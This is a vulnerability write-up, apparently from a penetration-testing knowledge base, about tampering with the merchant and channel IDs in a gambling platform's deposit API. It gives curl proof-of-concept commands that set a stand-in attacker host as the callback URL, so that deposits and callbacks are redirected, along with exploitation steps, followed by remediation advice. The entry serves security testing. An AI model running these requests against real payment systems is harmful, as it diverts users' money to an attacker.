---
title: Payment Channel / Merchant ID Tampering (Deposits Routed to Attacker's Account)
cve: None (business logic)
severity: critical
cvss: 9.4
product: In-house deposit/payment routing (gambling white-label)
versions: Any
ports: 80, 443
keywords: payment channel, merchant ID, deposit, routing, tampering, funds
entry: channelId / merchantId / notifyUrl of /api/pay/create
verified: false
sources: Compiled from public sources (business logic, no CVE)
---

## Fingerprint

```
POST /api/pay/create   {"amount":100,"channelId":3,"merchantId":""}
GET  /api/pay/channels → returns list of available channels
```

## Prerequisites

- Regular member account; able to capture the deposit order request.

## PoC

```bash
# 1) Place a normal order, note the order number and channel
curl -s -X POST https://target/api/pay/create -H "Authorization: Bearer <t>" \
  -H 'Content-Type: application/json' -d '{"amount":100,"channelId":3}' | jq '.data'

# 2) Change channel/merchant ID, check whether it is accepted
curl -s -X POST https://target/api/pay/create -H "Authorization: Bearer <t>" \
  -H 'Content-Type: application/json' \
  -d '{"amount":100,"channelId":3,"merchantId":"<attacker merchant ID>","notifyUrl":"https://attacker/n"}' | jq '.data.payUrl'
# Verdict: if the returned payment link's merchant/payee becomes the attacker's = hit
```

```bash
# 3) If only payUrl is returned, check whether its parameters contain a controllable merchant/uid
curl -s -X POST https://target/api/pay/create -H "Authorization: Bearer <t>" \
  -d '{"amount":1,"channelId":3}' | grep -o 'merchant[^&]*'
```

## Exploitation Steps

1. First place a normal order (1 yuan) to confirm the flow works;
2. Modify merchantId/notifyUrl and check whether the order response accepts them;
3. If accepted, it means "deposits go to the attacker" or "callback hijacked" — funds impact, directly critical;
4. Evidence: difference in payUrl between the two order responses.

## Remediation and Mitigation

- Channel and merchant ID should be selected server-side based on product configuration; ignore such fields in the request body.
- Fix the callback URL; verify amount/merchant/order number via signature.

## References

- OWASP WSTG-BUSL-01; CWE-472.
